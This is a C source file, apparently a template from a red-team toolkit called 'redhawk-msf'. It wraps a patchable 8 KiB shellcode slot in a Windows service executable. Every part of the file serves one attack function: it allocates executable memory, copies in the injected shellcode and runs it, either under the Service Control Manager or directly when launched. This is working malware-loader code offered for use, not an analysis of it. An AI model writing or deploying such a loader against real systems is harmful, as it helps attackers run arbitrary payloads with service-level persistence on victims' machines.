#include <windows.h>

/* Shellcode slot patched by redhawk-msf: 8 KiB, marker at the first byte.
 * volatile stops GCC from folding the copy into a constant pool, which would
 * leave the patched slot unused at runtime. */
__attribute__((used, section(".rdata"))) static const volatile unsigned char sc[8192] = {
    'R', 'H', 'S', 'C', '0', '0', '0', '1',
    'M', 'A', 'R', 'K', 'E', 'R', '!', '!'
};

static void load_sc(void *m) {
    unsigned char *dst = (unsigned char *)m;
    for (unsigned i = 0; i < sizeof(sc); i++) dst[i] = sc[i];
}

static SERVICE_STATUS_HANDLE status_handle;
static SERVICE_STATUS service_status;
static HANDLE stop_event;

static DWORD WINAPI run_shellcode(LPVOID unused) {
    (void)unused;
    void *m = VirtualAlloc(NULL, sizeof(sc), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!m) return 1;
    load_sc(m);
    ((void (__stdcall *)(void))m)();
    return 0;
}

static VOID WINAPI service_ctrl(DWORD ctrl) {
    if (ctrl == SERVICE_CONTROL_STOP || ctrl == SERVICE_CONTROL_SHUTDOWN) {
        service_status.dwCurrentState = SERVICE_STOP_PENDING;
        SetServiceStatus(status_handle, &service_status);
        if (stop_event) SetEvent(stop_event);
    }
}

static VOID WINAPI service_main(DWORD argc, LPTSTR *argv) {
    (void)argc;
    (void)argv;
    status_handle = RegisterServiceCtrlHandlerA(argv && argv[0] ? argv[0] : "RedHawkService", service_ctrl);
    if (!status_handle) return;
    service_status.dwServiceType = SERVICE_WIN32_OWN_PROCESS;
    service_status.dwCurrentState = SERVICE_START_PENDING;
    service_status.dwControlsAccepted = 0;
    service_status.dwWin32ExitCode = 0;
    service_status.dwServiceSpecificExitCode = 0;
    service_status.dwCheckPoint = 0;
    service_status.dwWaitHint = 3000;
    SetServiceStatus(status_handle, &service_status);

    stop_event = CreateEventA(NULL, TRUE, FALSE, NULL);
    HANDLE t = CreateThread(NULL, 0, run_shellcode, NULL, 0, NULL);
    service_status.dwCurrentState = SERVICE_RUNNING;
    service_status.dwControlsAccepted = SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN;
    service_status.dwWaitHint = 0;
    SetServiceStatus(status_handle, &service_status);

    if (stop_event) WaitForSingleObject(stop_event, INFINITE);
    service_status.dwCurrentState = SERVICE_STOPPED;
    SetServiceStatus(status_handle, &service_status);
    if (t) CloseHandle(t);
    if (stop_event) CloseHandle(stop_event);
}

int main(void) {
    SERVICE_TABLE_ENTRYA table[] = {
        { (LPSTR)"RedHawkService", service_main },
        { NULL, NULL }
    };
    if (!StartServiceCtrlDispatcherA(table)) {
        /* Run directly when launched outside the Service Control Manager. */
        run_shellcode(NULL);
    }
    return 0;
}
